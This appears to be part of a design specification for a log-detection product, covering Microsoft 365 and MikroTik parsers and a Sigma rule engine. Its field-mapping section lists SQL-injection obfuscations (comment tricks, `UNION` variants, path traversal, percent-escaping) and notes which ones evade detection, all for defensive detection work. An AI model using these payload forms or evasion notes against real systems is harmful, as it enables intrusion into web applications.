- Time: `CreationTime`, which Microsoft documents as UTC and writes without an offset; one with an offset keeps it. A record without a readable time is rejected (`invalid timestamp`).
- Host: the request's; for the connector, its name. A record names no machine.
- User: `UserId`, the user principal name of whoever acted, with A to Z lower-cased, so one account is one correlation group however it was typed. The steps of a second factor say `Not Available` there, whoever's they are: the user is then the account's object id, from `UserKey`, and a record without one has no user (S17-T02). `Unknown`, which whoever signs out has, is nobody either (S89).
- Address: `ClientIP`, else `ActorIpAddress` (Entra ID records, where the schema says `ClientIP` is null; the recorded ones carry both), else `ClientIPAddress` (mailbox records); a port after an address is removed.
- Fields (§3.1): the record's scalar properties under their own names, then the pairs of `ExtendedProperties` and `Parameters` where the record has no property of that name, then `ModifiedProperties.<Name>.NewValue` and `.OldValue`; names outside `^[A-Za-z][A-Za-z0-9_]{0,127}$` (dots allowed after the first character for `ModifiedProperties`, which Entra ID writes as `Role.DisplayName`) stay out, at most 256, the first value of a name winning. `event.provider` is `Workload`, `event.code` the record type, `organization.id` the tenant, `user.target.name` the account an Entra ID change (record type 8) was made to, from `ObjectId` or `Target`, and `m365.role` the role of a role change.
- Forwarding: the addresses in `ForwardTo`, `ForwardAsAttachmentTo` and `RedirectTo` (inbox rules) and `ForwardingSmtpAddress` and `ForwardingAddress` (`Set-Mailbox`), split on separators, each piece checked on its own, `smtp:` removed, at most 100, are `m365.forward_to`. `m365.forward_external` is true when one of them is outside the envelope's domains and the domains below them, or, without an envelope, outside the domain of the user who made the change. Reading fails closed (S17-R10): a piece with an `@` that is not a plain address (letters outside ASCII, a final dot, two `@`, an address literal) is kept as an address, lower-cased, its domain in ASCII form when it has one (`exämple.net` is `xn--exmple-cua.net`), cut to 320 characters, and it is outside unless that domain is inside. A recipient named by display name, alias or GUID, which these parameters also take, is not an address and is not resolved.

Operations are compared without regard to case, spaces around them or a final period (Microsoft writes `Add user.` in one page and `Add User.` in another):

| Operation | action | category | outcome |
| --- | --- | --- | --- |
| `UserLoggedIn`, `UserLoginFailed` | `m365_signin` | authentication | `failure` for `UserLoginFailed`, any `LogonError` but `None` (S89), or an AADSTS code other than `0` (`ErrorNumber` in a tenant's records, `ErrorCode` in the schema; S17-T03); `success` otherwise. `ResultStatus` is not used: for these records it says only that the HTTP operation succeeded |
| `UserLoggedIn` whose `RequestType` is `OAuth2:Logout` and that has no error: somebody signs out (S89). With one it is a sign-in that failed (S91) | `m365_signout` | session | from `ResultStatus` |
| `Add member to role.`, `Remove member from role.` | `m365_role_member_added`, `m365_role_member_removed` | iam | from `ResultStatus` |
| `Add user.`, `Update user.`, `Reset user password.` | `m365_user_created`, `m365_user_changed`, `m365_password_reset` | iam | from `ResultStatus` |
| `Disable Strong Authentication.` | `m365_mfa_disabled` | iam | from `ResultStatus` |
| `User deleted security info`, `Admin deleted security info` | `m365_mfa_method_removed` | iam | from `ResultStatus` |
| `New-InboxRule`, `Set-InboxRule`, `Remove-InboxRule` | `m365_inbox_rule_created`, `m365_inbox_rule_changed`, `m365_inbox_rule_removed` | configuration | from `ResultStatus` |
| `UpdateInboxRules` (desktop Outlook) | `m365_inbox_rules_updated` | configuration | from `ResultStatus` |
| `Set-Mailbox` | `m365_mailbox_changed` | configuration | from `ResultStatus` |
| anything else | `other` | other | from `ResultStatus` |

`ResultStatus` gives `success` for `Succeeded`, `Success` and `True` (Exchange administration), `failure` for `Failed`, `Failure` and `False`, and `unknown` for anything else, `PartiallySucceeded` included. Logsources are `{product: m365, service: audit}` for every record: SigmaHQ's `m365` rules under `service: audit` test these records' own field names, while its `exchange`, `threat_detection` and `threat_management` rules test another collector's shape (`eventSource`, `eventName`, `status`), so routing records there would only look like coverage (S17-10). `db/logsources.ts` gives stored `m365_audit` events the same.

### 4.10 MikroTik (S66)

`packages/server/src/parsers/mikrotik/`: the log of RouterOS. As it comes (`remote-log-format=default`, which is also what version 6 sends unless `bsd-syslog` is on), each datagram is the topics of the entry and its message, `system,error,critical login failure for user admin from 198.51.100.7 via ssh`, with no priority, time nor name. With `syslog` there is a header of RFC 3164 before the message (§4.5), with the time in either of its forms, and the topics only with `add-topics-string=yes`. RouterOS writes no tag, so what looks like one (`input: in:ether1 ...`) is of the message. CEF is rejected with a reason that says to use the default format.

Topics: two to ten words with commas between them at the start, one of them a level (`critical`, `error`, `warning`, `info`, `debug`, `packet` or `raw`). When they are there, a message is only read as one of the forms below if it has the topic of the form, because what a machine says of itself is in other messages too, as its name is in those of DHCP.

Time: the header's, else when it was received. Host: the one of the envelope, else the header's, else the request's.

| Message | Topic | action | category | outcome |
| --- | --- | --- | --- | --- |
| `login failure for user <user> from <address> via <service>` | `system` | `admin_login` | authentication | failure |
| `user <user> logged in from <address> via <service>` | `system` | `admin_login` | authentication | success |
| `user <user> logged out from <address> via <service>` | `system` | `admin_logout` | session | success |
| `<what> by <who> (<command>)`, where `<what>` says added, changed, removed, moved, scheduled, enabled or disabled | `system` | `config_change` | configuration | success |
| `configuration flagged, ...` | `system` | `config_flagged` | configuration | unknown |
| `user <user> authentication failed`, with `<number>: ` before it or not | `ppp` with `l2tp`, `pptp`, `sstp` or `ovpn` | `vpn_login` | authentication | failure |
| `<user> logged in, <address inside> from <address>` | the same | `vpn_tunnel_up` | authentication | success |
| `<user> logged out, <seconds> ...` | the same | `vpn_tunnel_down` | session | success |
| the last three | `ppp` with anything else, such as `pppoe` | `ppp_login`, `ppp_logout` | the same | the same |
| `first L2TP UDP packet received from <address>`, `TCP connection established from <address>`, `connection established from <address>, port: ...` | `l2tp`, `pptp`, `sstp` or `ovpn` | `vpn_connection` | network | unknown |
| `<prefix> <chain>: in:<interface> out:<interface>, ... proto <protocol>, <address>:<port>-><address>:<port>, len <bytes>` | `firewall` | `firewall_traffic` | network | unknown, since RouterOS does not write what the rule did |
| anything else | | `router_event` | other | unknown |

Each form is read from its end, where the router writes the address, because whoever tries a name chooses what is in its place. In a change, `<who>` is a user (`admin`), a user with the way in and the address (`ssh:admin@192.0.2.7`) or a task of the router (`scheduler:nightly`), which is not a user. `source.ip` is the address when it is one; somebody of the same network can get in by the MAC, which goes to `source.address`.

Fields: `mikrotik.topics`, `log.level`, `mikrotik.service` (the way in), `mikrotik.change` and `mikrotik.command`, `mikrotik.task`, `mikrotik.tunnel`, `client.address` (the one inside of the VPN), and of what goes through `mikrotik.chain`, `mikrotik.prefix`, `mikrotik.connection_state`, `mikrotik.in`, `mikrotik.out`, `source.mac`, `network.transport`, `destination.ip` and `destination.port`; and `observer.vendor`, `observer.product` and `observer.name`.

## 5. Sigma engine (`packages/server/src/detection`)

Reference semantics: the Sigma specification (https://github.com/SigmaHQ/sigma-specification) and pySigma's behavior. When this section and pySigma disagree, follow pySigma and record it in your session's `docs/decisions/S<N>.md` — except where this document states a deliberate deviation (D-010 in §6).

### 5.1 Loading

- One YAML document per file (`yaml` package); multi-document files are unsupported. A key that a map has twice is an error. Each key is looked up once (`rules/yaml.ts`): a rule of the dashboard can be one map of 15,000 keys, and comparing each one with the others took three seconds each time that it was read.
- YAML 1.2, but for one thing: a number that is written with zeros in front is the text that was written (S57, `rules/yaml.ts`). `00123456` is part of a name, and the version of YAML that pySigma reads keeps it too.
- Required: `title`, `id` (UUID), `logsource` (not for correlations), `detection` with `condition` (or `correlation`).
- Skip `status: deprecated` and `status: unsupported`.
- Metadata per §3.3. The rules of the repository are compiled once, at startup. The ones that are written in the dashboard are added to them then, and again each time that one of them changes (S30, §5.12).
- `npm run rules:update` brings a newer version of the SigmaHQ rules (S31, [DETECTION.md](DETECTION.md#updating-the-sigmahq-rules)). It takes the folders that `detection/vendor/folders.ts` lists and, of `rules-emerging-threats/`, the rules whose logsource some parser gives (`parsers/given.ts`).

### 5.2 Logsource routing

A rule applies to an event when, for at least one entry of `event.logsources`, every key the rule's `logsource` sets (`product`, `service`, `category`) equals that entry's value (case-insensitive). Keys the rule does not set are ignored, so `{product: linux}` applies to every Linux event. `definition` is documentation only. Build an index from logsource to compiled rules at load time.

### 5.3 Value matching and modifiers

Selections:

- A map: every field must match (AND). A list of values for a field: any value matches (OR), unless `|all`.
- A list of maps: any map matches (OR).
- A plain list of values (keywords): any value appears in `message` (OR, or AND with `|all`). Keyword values are implicitly wrapped in `*…*` (substring search). When `message` has only the beginning of a line that was longer, they are looked for in the texts of the fields too, which go after it in the order of their names, each thing once (S70-02). When the line is the JSON of an event (`windows_event`, `sysmon`, `m365_audit`, `caddy_access`), they are looked for in what it says and not in how JSON writes it: `\"` is a quote, `\\` one backslash and `\u00f1` an `ñ`, each escape read once. In a line of `traefik_access` that begins like JSON they are looked for both ways, since its text can begin so (unseen review, R02).

Field names (S11): a rule finds a field without regard to ASCII case, because shippers rename keys: `CommandLine` in a rule matches an event key `commandline`. A key with the rule's exact spelling wins; otherwise, of the keys that differ only in the case of A to Z, the one that sorts first, so capitals before small letters (S18-S31 review: until then it was the first in the event's own order, which PostgreSQL does not keep, so an event with two such keys could match a rule when it arrived and not when it was read back, or the other way round). No other character folds, so `İ` or the Kelvin sign never stand for `i` or `k`. This holds wherever a rule names a field: detection items, `fieldref`, `group-by` and `condition.field`, and `npm run rules:lint` compares field names the same way. It costs nothing measurable: the lookup runs only when the exact key is missing and compares lengths first (`docs/decisions/S11.md`, S11-05).

Strings:

- Case-insensitive by default. `*` matches any sequence (including empty), `?` exactly one character.
- Escaping (pySigma `SigmaString`): `\*`, `\?` and `\\` produce a literal `*`, `?` and `\`. A backslash followed by any other character is a literal backslash (so Windows paths need no escaping).
- Numbers in rules are compared as their decimal string form against the field's string form.
- `null`: matches when the field is absent, null or the empty string. `''` matches only the empty string. In a rule that asks for both of the same field, `null` is only a field that is not there (S57).
- A field missing from the event never matches a non-null value.

| Modifier | Meaning |
| --- | --- |
| `contains` / `startswith` / `endswith` | wrap the value as `*v*` / `v*` / `*v` |
| `all` | every value in the list must match |
| `windash` | every `-` or `/` that starts an option — preceded by the start of the value or a non-word character and followed by a word character (pySigma's `\B[-/]\b`) — may be any of `-`, `/`, `–` (U+2013), `—` (U+2014), `―` (U+2015); positions vary independently (all combinations), so `' -s -i cmd'` also matches `' /s -i cmd'` |
| `re` | regular expression, unanchored, case-sensitive; sub-modifiers `i` (ignore case), `m` (multiline), `s` (dot matches newline). See §5.6 |
| `cased` | case-sensitive comparison |
| `base64` | match the standard base64 encoding of the value |
| `base64offset` | match any of the three offset encodings (pySigma algorithm below); used with `contains` |
| `utf16le` / `wide`, `utf16be`, `utf16` | encode the value in that encoding before `base64`/`base64offset` (`utf16` adds a BOM) |
| `cidr` | the field is an IP address inside the given IPv4/IPv6 network. An address alone is a network of one (S57) |
| `exists` | `true`: the event has the field, whatever it says, also nothing; `false`: it does not |
| `lt` / `lte` / `gt` / `gte` | numeric comparison; non-numeric field values never match |
| `minute` / `hour` / `day` / `week` / `month` / `year` | that part of a date, as the event has it written, without converting its time zone. Alone it has to be the number; with `lt`, `lte`, `gt` or `gte` after it, it is compared. Weeks are those of ISO 8601. What is not written as `2026-12-23 22:15:19` or `2026-12-23T22:15:19Z` never matches |
| `fieldref` | the field equals the value of the field named by the value (case-insensitive). With `contains`, `startswith` or `endswith` after it, that value is somewhere, at the beginning or at the end; an empty one is nowhere |
| `neq` | the opposite of the rest of the item: none of the values, or not all of them with `all`. As in pySigma, a field that is not there is different too. Not for keywords |
| `expand` | unsupported (placeholders) |

`base64offset` (pySigma):

```text
for i in 0, 1, 2:
  encoded = base64(i spaces + value)
  start   = [0, 2, 3][i]
  end     = [none, -3, -2][(len(value) + i) % 3]
  variant = encoded[start:end]
```

### 5.4 Condition grammar

```text
condition  := or_expr
or_expr    := and_expr ( "or" and_expr )*
and_expr   := not_expr ( "and" not_expr )*
not_expr   := "not" not_expr | primary
primary    := "(" or_expr ")" | quantifier | identifier
quantifier := ( "1" | "any" | "all" ) "of" ( pattern | "them" )
identifier := [A-Za-z0-9_-]+
pattern    := identifier characters plus "*" wildcards
```

Keywords are case-insensitive. `them` means every search identifier except those starting with `_`, and a pattern takes one of those only when it starts with `_` itself. A pattern that matches no identifier makes the rule unsupported. A `condition` given as a list means the OR of its items.

### 5.5 Unsupported features

Skip the rule and record `unsupportedReason` (a short code plus detail, e.g. `modifier:expand`, `condition:aggregation`, `regex:not-re2`): aggregation syntax in conditions (`| count() by …`), `near`, `timeframe` outside correlation rules, `expand`, unknown modifiers, multi-document YAML, regular expressions that are not in the syntax of RE2 or that ask for too much (§5.6).

### 5.6 Regular expressions

The patterns of `|re` run on what an attacker writes. They have the syntax of RE2, which has no backreferences and no lookaround; a pattern with those makes the rule unsupported. The engine looks for them itself (S30c), so that a text costs what its length says and nothing in it can make it cost more.

- **Read** (`sigma/regex-syntax.ts`). An expression becomes a tree: what comes after what, one of several, how many times. The classes are ranges of characters (`sigma/characters.ts`).
- **Prepared** (`sigma/regex-places.ts`). With its counted repetitions written out, an expression has one place for each character that it takes. `ab{2,3}` has four: `a`, `b`, `b` and one `b` more that can be missing. What is kept of them is which ones can come after each, which ones can begin a match and which ones can end it, and for each character the places that take it.
- **Looked for.** While a text is read there is one bit for each place, that says whether a match can be there. With each character all the bits go on to the places that come after, and those that do not take that character are put out. When one of the last places is lit there is a match. It is the automaton of Glushkov, followed in the bits of a number.

What it does for each character is the same with any text: `work` in the code, some operations for each 32 places and for each jump between places that are not next to each other. An expression can ask for 4,000 at most, and so can all those of a rule that is written in the dashboard (§5.12). The rule of SigmaHQ that asks for most asks for 295.

What it keeps in memory is counted too: `size`, the numbers of its tables and of the ranges of its classes. An expression can keep 60,000, and so can all those of a rule of the dashboard; those of the rule of SigmaHQ that keeps most keep 2,004. A class of 25,000 characters that are not next to each other asks for 9 and kept 2.7 MB (S25-S30 review). The scripts of Unicode have the names that RE2 has for them (`\p{Greek}`, not `\p{Grek}`), and all of them are read in one pass.

The worst line of 8,192 characters that was found for each expression, on the machine where it was written, with RE2 (`re2-wasm`, the engine until S30c) and now:

| Expression | Asks for | With RE2 | Now |
| --- | ---: | ---: | ---: |
| `whoami\|ipconfig` | 11 | 2 ms | 0.2 ms |
| `(Copy-Item\|cpi) .{2,128} -Destination …`, of SigmaHQ | 74 | 981 ms | 0.6 ms |
| `a.{1,200}x` | 53 | 6,058 ms | 0.5 ms |
| `\W?\S{0,80}x` | 32 | 6,901 ms | 0.4 ms |
| `.{1,1000}x` | 203 | 24,310 ms | 1.4 ms |

With ordinary lines an expression of the rules takes 1.2 µs, and 2.3 µs with RE2.

The rest is so that few expressions look at few texts:

- Of a field, 32,767 characters are stored and looked at (S70), and 8,192 of `message`. A longer line of auth.log, the journal, syslog or a MikroTik, which has no fields that say it again, is also `event.original` (S77). An event where something was cut has `log.flags: truncated`.
- An expression looks only where it can match: the texts that every match of it has are read from its tree (`sigma/pieces.ts`) and looked for with the other literals, for all the rules at once. What cannot be read from it asks for nothing.
- Patterns are lower-cased when they are compiled, and the values of an event once for all the rules.
- Simple wildcard patterns are `startsWith`, `endsWith`, `includes` or an equality, and not expressions. A part with `?` is looked for where its longest run of text is and, when that is in many places where the part is not, with one bit for each of its places, so a value is read once (S25-S30 review).

`test/detection/regex.test.ts` compares it with RE2 itself (S30c-02).

### 5.7 A rule over the stored events (S21)

The page of a rule can look for it in what is stored: from before it was there, or while it was disabled. `packages/server/src/hunts.ts` runs it, one at a time.

- **The engine is the live one** (`detection/hunt.ts`): another instance of it, with only the rule and, for a correlation, those it refers to. A disabled rule runs the same. A correlation is also given the events from before the period, as far back as its window reaches with those of the rules it chains on, and only the matches whose last event is inside the period count. One that time decides (§6) is decided up to the end of the period, and a silence counts when it was complete inside it. Its windows begin with the first event that is read, so they can be divided otherwise than they were live.
- **PostgreSQL leaves out what cannot match** (`db/hunt-events.ts`). `saidByDetection` reads from the rule what an event has to say to match it, whatever the field: the values of each selection, all or any of them, joined as the condition joins them. A `not`, a regular expression, a comparison and an address range say nothing. The whole words of those values, and how the last one begins, are looked for in the index of §8.7, all in one question, together with the sources whose events the rule can read (`sourcesFor`). What comes back can be more than what matches and never less, and the engine decides.
- **In order, a day at a time.** The events of a day come through a cursor, 200 at a time, in the order the pipeline gives them live (§6.2), and between two pages the server attends to the rest. Each day is a transaction of its own, so its table is free once it is read, and PostgreSQL has five minutes for it.
- **What it leaves** is a row in `hunts` (migration 015), the last one of each rule: how far it got, how many events the rule was given, how many matched, how many alerts that would be if nobody closed any (§7), when the first and the last happened, the matches by hours, or by days past three days, with the midnight of whoever asked, and the newest 50 with the time and the id of their last event. While it runs, the row is written twice a second at most.
- **It raises no alerts,** and touches neither the live windows nor the count of the rule.
- **It leaves out what an exception would** (§5.9, S26): those of the rule and the ones for every rule, as they were when it began. How many matches that was is in `left_out`, apart from the ones it found, and the exceptions do not count them.
- **It ends.** Stopping it or closing the server cancels its query in PostgreSQL, and what it had found stays, as `stopped`. One that a server left `running` becomes `stopped` when the next one starts.

### 5.8 Why a rule raised an alert (S21b)

`GET /api/alerts/:id` says what made the rule match. The page of the alert and the panel beside the list show it: what the rule asks for next to what the event says, with the part that matched marked. `packages/server/src/detection/why.ts` works it out when the alert is opened. Nothing is stored.

- **The rule is read again, part by part** (`sigma/parts.ts`), and each field and each value of a list is evaluated on its own with the functions of the engine. So a reason is always something that the engine takes, and an alert whose rule changed since, and does not match any more, has none (`why: null`).
- **What counts is what the condition needed.** Of an `or`, or of `1 of`, the parts that hold; of a selection with several alternatives, the first that matches. What a `not` leaves out is no reason: that the rule has exceptions, and the event is none of them, is said once (`exceptions`). A few rules have nothing but exceptions, and then there are no reasons to give.
- **It is about one event,** the newest of the alert that the rule matches (`eventId`).
- **A reason** has the field, or null for the whole line; how it is compared (`REASON_KINDS` in `packages/shared/src/why.ts`); what the rule looks for that is there, up to five values of a list; whether it is written in base64 or UTF-16; and what the event says, in parts: text, with a flag for what matched, or how many characters are left out. Of a long value it keeps 60 characters on each side of a match.
- **When the log calls the field otherwise** (§5.10) the reason has both names, the one of the rule and those of the event (`from`), and of a field with several values it shows the one that matched (S25).
- **What the log has goes first, and what it does not have is said** (S79). An address is looked at as it came and as the server reads it (§5.10). When the one that came is enough, that is the reason, and for a word that is looked for in the whole line, the line alone. When it takes a reading, the reason shows that reading alone and has `read`, and the page says beside it that the log has it written in another way. Nobody quotes in a report a request that nobody sent. The line of a log is what is stored of it. A rule looks for a word in the line as it says things, which is another text for a line of JSON, without its escapes, and for an entry of the journal, with its program in front (§5.3, S76): when the word is only there, that is a reading too, and the page says so of a line as it does of an address (review of 0.4.4, R08).
- **Where it is in the value** comes from `locatePattern`, the same walk as `compilePattern` with the places kept, and from the first match of a regular expression. The few letters that change length in lower case, as `İ`, leave the reason without its place.
- **For a correlation** it says what it counts, adds up or waits for: the number that it takes, of what, within how long, of which rules, and the fields that its events have in common with their values. The value of an alias is not there: which rule an event is of is not known here, and each has its own field for it.

### 5.9 Exceptions and levels (S26)

An exception says what is normal here, so that a rule raises no alert for it. People write them from an alert, from the page of a rule or from the page of exceptions, and the engine applies them (`packages/server/src/detection/exceptions.ts`).

- **It decides about alerts, and about nothing else.** The engine looks at the exceptions when a rule is about to raise its alert. The rule matched all the same, so a correlation goes on counting what an exception of one of its rules leaves out, and has its own (S26-01). A building block raises no alerts and has none. The alerts of monitors (§7.1) do not come from the engine and are not affected.
- **What it says.** Its rule, or null for every rule, and from one to ten conditions, all of which have to hold. Each one has a field, with the name that the event shows, how it is compared, and up to fifty values, of which one is enough: `is`, `starts`, `ends` and `contains`, without regard to case, or `network`, which takes an address or a network of `/8` at the widest (`/16` in IPv6). A value is what it looks like: `*` is an asterisk. A part of a value has three characters at least. A field that the event does not have fulfils nothing.
- **For a correlation,** what is looked at is what its events have in common: the fields of its `group-by`, with one value each. The API takes no other.
- **It ends,** one year after it was written or renewed at most, and ninety days when it is for every rule. It leaves out what happened before its end, by the detection time (§6.2), whenever that arrives. Somebody can end it before, and then it leaves out nothing from the next event on.
- **The first one that holds is the one that counts,** those of the rule before the ones for every rule, and the oldest first. Each has how many times it kept a rule quiet and when the last one was.
- **Those numbers are written with the alerts** of the same events, in one transaction (`AlertSink.upsert`). What a write that failed had waits for the next one, added up, one number for each exception, and holds back neither an alert, nor a request, nor a checkpoint. After a restart, what came after the last checkpoint is counted again (§6.3).
- **The engine has what is stored.** A change is written first, with its row in the audit log, and then the rule catalog reads the exceptions again and gives them to the engine, which uses them from the next event on. If that reading fails, the change is there all the same and the next batch reads them before its first event.

**What it would have done** (`db/exception-reach.ts`). `POST /api/exceptions/reach` tries one that is being written on the alerts of the last thirty days: the newest 500, with the events that each one holds. An alert is covered when all of its events fulfil the conditions, and it holds the events of all its matches: it keeps those of the first hundred, so one that counts more is not covered, because nobody can say what the others were (S18-S31 review). For a correlation the values come from its deduplication key, and when that can be read in two ways the alert is not covered. The same is what closes the open alerts when somebody asks for it with the new exception.

An alert that counts more than it keeps is the kind that an exception is written for: a scanner is one alert of six hundred requests. So the answer has those apart (`partly`), when all that they keep holds, and the dashboard says that nobody can look at the rest instead of saying that the alert would have been raised all the same. Whoever writes the exception from an alert sends its id, and that one is closed with the others when all that is kept of it holds, however many events it counts and whatever its day: they have it in front of them. `own` says whether it holds, and when it does not the dashboard says that this one would be raised again (S54).

**The noise** (`db/noise.ts`). `GET /api/noise` has the ten rules with the most alerts in the last 7, 30 or 90 days, of those that have more than one: how many of the closed ones were a false alarm or something normal, and the host, the user and the address that are in more than half of them.

**The level.** A rule can have another level here than the one its author gave it (`rule_state.level`). Its alerts take it from then on, and those that exist keep theirs. `RuleMeta` has the two.

### 5.10 What the rules call a field (S25)

SigmaHQ's rules for a proxy, for DNS, for an antivirus and for a firewall are for no product. They ask for `c-useragent` or `query`, where FortiOS writes `agent` and `qname`. pySigma has a processing pipeline for each product, which writes a rule again with its names. Here a rule is compiled once and looks at the events of every source, so it is the event that answers to both names (`packages/server/src/detection/mapping.ts`).

| Rules for | Log | The rule asks for | The log has |
| --- | --- | --- | --- |
| a proxy | FortiGate: web filter and HTTP transactions | `c-uri`, `cs-uri` | `url`. When that is only the path, as in older versions, also the whole address, with `hostname` and the scheme that `service` says |
| | | `c-uri-stem`, `cs-uri-stem`, `c-uri-query`, `cs-uri-query`, `c-uri-extension` | that part of `url` |
| | | `cs-host`, `cs-method`, `cs-referrer` | `hostname`, `httpmethod`, `referralurl` |
| | | `r-dns` | `hostname`, as `cs-host`, which the taxonomy asks to use in its place (S57) |
| | | `cs-bytes`, `sc-bytes` | `sentbyte`, `rcvdbyte` (S57) |
| | | `c-useragent` | `agent`, or `useragent` |
| | | `sc-status` | `statuscode`, which only the HTTP transactions have |
| DNS | FortiGate: DNS filter | `query`, `record_type` | `qname`, `qtype` |
| | | `answer` | each address in `ipaddr` |
| DNS | Sysmon, event 22 | `query` | `QueryName` |
| an antivirus | FortiGate: antivirus | `Signature`, `Filename`, `Action` | `virus`, `filename`, `action` |
| an antivirus | Microsoft Defender | `Signature`, `Action` | `ThreatName`, `ActionName` |
| | | `Filename` | each place in `Path`, without the kind in front of it (`file:_`) |
| a firewall | FortiGate: traffic, and its other three logs | `src_ip`, `src_port`, `dst_ip`, `dst_port` | `srcip`, `srcport`, `dstip`, `dstport` |
| a firewall | FortiGate: traffic | `username` | `user`, or `unauthuser` (S57) |
| a web server | nginx, Apache, Caddy and Traefik | `cs-uri-query` | what comes after the `?`, or nothing, and the whole address too (S75); with something after the `?`, also the path alone, which is what the rules that say how it ends mean (before-next review, R05) |
| | | `cs-uri` | the whole address |
| | | `cs-method` | the method, and `GET` too when something is asked for after the `?` (S77) |
| | | `cs-referrer` | `cs-referer` |
| sudo (the service of the rule) | auth.log, the journal and the collector | `USER`, `COMMAND`, `PWD`, `TTY` | `sudo.target_user`, `sudo.command`, `sudo.pwd`, `sudo.tty` (S76) |

- **Only the rules see these names.** An event is stored, searched and shown with those of its log. They are worked out when a rule looks, so what was stored before S25 has them too, and a rule can run over it (§5.7).
- **Which ones an event has** depends on its source and on the category that its parser gave it (§4), or its service for sudo. For the names of the table only what the table says counts. No log writes a field with one of them, so an event that has one is of somebody who found how to write in the log, and it would hide the true one.
- **A field can have several values** (`EventView.each`). Some rules look for the whole address in `c-uri` and some for the path alone, and Defender writes in one text every place where a threat is. What a rule asks for has to hold for one of the values, with `|all` everything for the same one, and a filter leaves the event out when it holds for one. Elasticsearch and Splunk read a field with several values in the same way. `group-by`, `condition.field` and the exceptions (§5.9) take the first.
- **An address is what it says and not only how it was written** (S75, `parsers/web/address.ts`). Whoever sends it can write any letter as `%55`, a space as `+`, `%09` or a comment of SQL, and `//` or `/./` in the path, and the server answers the same. So `cs-uri`, `cs-uri-stem` and `cs-uri-query`, those of a FortiGate and the line that a word is looked for in have several values: what came, with its letters and digits unescaped and a path without `//` and `/./`; without its escapes, once and then up to three times; and what that says to a database and to whoever opens a file. That last one has one space for each blank, control character or comment, in the path as in the query, and one bar for `//` and `/./`; the path is there with `/x/../` taken out, the query with it and without it, where a `..\` is a `../` too, and the query also with those spaces as `%20`, which is how many rules write them. All of these are of the address as it is written and, when that is another text, of the address as it was sent: without the `\x22` of nginx and the `\"` of Apache for a quote (S79). Caddy and Traefik write a `\` as it came, so both are read, and each server has the reading that is true of it; read only in the second way, `'\x2F\x2A'` in what Caddy wrote was a comment that hid what came after it (review of 0.4.4, R07). Each one only when it is another text, and in nearly every request none is. `%00` stays as it is, since rules look for it. The body of a request, its cookies and its passwords are in no access log.
- **A comment is read as a database reads it** (before-next review, R04): from left to right, and what opens first is the comment, whatever it has in it. One that opens and closes ends where it first closes, as for MySQL, MariaDB, Oracle and SQLite, and what is in `/*!50000 … */` or `/*M!100000 … */` stays, since those two run it. When one opens in another there is a second reading, where it ends at its own closing as for PostgreSQL and SQL Server. `--`, a blank and the rest of its line is a comment for every database, and any control character is that blank for MySQL and MariaDB, not only a space or a tab. PostgreSQL takes `--` for one whatever comes after it, and ends its line at a `\r` too, so the second reading has it so, and there is one whenever an address has `--` (version 0.4.4 review, R10). `--` or `#`, one word or none, and the end of the line is how sqlmap writes a space; with more than that these two readings leave it alone, because `2--(0)` is arithmetic for MySQL and `#` is a sign for PostgreSQL, and what one of them runs would be out of sight for being a comment to the other. For the same reason they take no comment of a line that has a quote in it, which could be of a text of SQL. Whoever attacks puts one there all the same, so when a line ends in an address with `--` or `#` there are two readings more, one as MySQL has it and one as PostgreSQL does, where each comment of a line is one whatever it has in it (S90). What they hide when that was of a text, the first two have. In every reading a comment that never closes is none, a comment of a line needs the end of its line, and each parameter is read by itself before the whole query is: `x=/*` before an attack hides nothing, and an attack that an application joins from two parameters is seen too.
- **What that reading does not see.** A text of SQL that has the opening of a comment in it, when the comment after it is one that only another reading sees: `name<>'#x' UNION#two words` and a new line, for MySQL. Nothing here knows where a text of SQL begins and ends, which depends on where the application puts what it is given. Of 5,262 requests with `UNION SELECT` and 56 ways of writing each space, which MariaDB 10.11 or PostgreSQL 16 ran, nine are seen by nothing, and each of them has such a text (S90). What is other words and not another way of writing a space, as `UNION(SELECT` or `UNION DISTINCT SELECT`, the rule of SigmaHQ does not have, and `centinela-web-sql-injection-probe` does (S79). Each of these got its answer from a real database and is in `test/detection/web-rules.test.ts`, so that whoever changes it finds it there.
- **What the log does not say is absent.** FortiOS writes an empty field for what it did not see, and that is not the same as a request without a user agent. The rule that looks for one, `proxy_ua_empty.yml`, finds nothing in these logs.
- **The words of a value are words of the event,** all but the first and the last, which can be cut. So PostgreSQL finds what a rule needs by its words as for any other (`db/search-sql.ts`).
- **Limits.** Of a text that is a list, as much as of any field (§5.6) and a hundred values.

How many rules there are of each category, and what they ask for that none of these logs has, is in [rules-report.md](rules-report.md). `network/firewall/` is the only folder of SigmaHQ for these categories that is not here: it is one rule about every connection to ports like 80 (S25-05).

### 5.11 What the rules have to look at (S29)

A rule finds nothing when no log of the kind that it asks for arrives, and nothing says so. Without Sysmon or process auditing on Windows, half of the rules are on and see nothing. `GET /api/coverage` says which rules wait for a log and what somebody would have to connect (`packages/server/src/detection/coverage.ts`).

**Feeds.** A feed is what somebody connects: a program or a log to turn on, in one kind of machine or service. `parsers/given.ts` has every logsource that a parser gives, with its feed, so what a rule waits for comes from the parsers and not from a second list.

| Feed | What it is |
| --- | --- |
| `windows_sysmon`, `windows_security`, `windows_powershell` | Those logs of Windows |
| `windows_channels` | Its other logs: System, Application, Microsoft Defender and the rest |
| `linux_sysmon` | Sysmon for Linux, by syslog or the journal |
| `linux_logs` | The other programs of Linux |
| `web_access`, `fortigate`, `mikrotik`, `m365` | The access log of nginx and Apache, a FortiGate, a MikroTik, Microsoft 365 |

- **What is written down.** Of each event that is accepted, the logsources of the rules that it has, with its feed: `windows_sysmon windows||dns_query` (`detection/arrivals.ts`). They are kept for each stream with the last day that something like it arrived (`ingest_streams.arrivals`, §8.1), once a day each. The logsources of the event itself are not kept: a line can say that it is of any program, and the rules ask for some eighty.
- **When a rule has something to look at.** Somebody who has sent anything in the last 7 days has sent a log of its kind in the last 30. Some kinds are rare, and a laptop that has been off for a week sees nothing. A correlation that counts needs one of its rules to have logs, one that waits for all of them to match, all, and one that waits for some of them (`temporal` with `gte: 2`), that many.
- **Logs that come only when something is wrong.** The rules for an antivirus look at the threats that Microsoft Defender found. They are ready when its log arrives, which has something every day, and not when it finds the first one.
- **What it does not say.** That something arrives is not that all of it does: a configuration of Sysmon that leaves out a folder sends processes all the same.
- **By hand.** What somebody uploads and what the command line reads counts, because the rules look at it. It is of no machine, and the page says so.
- **In the matrix,** `waiting` is how many of the rules of a technique have nothing to look at. The view of coverage colors a cell by the others, and one whose rules all wait is drawn apart.

### 5.12 Rules written in the dashboard (S30)

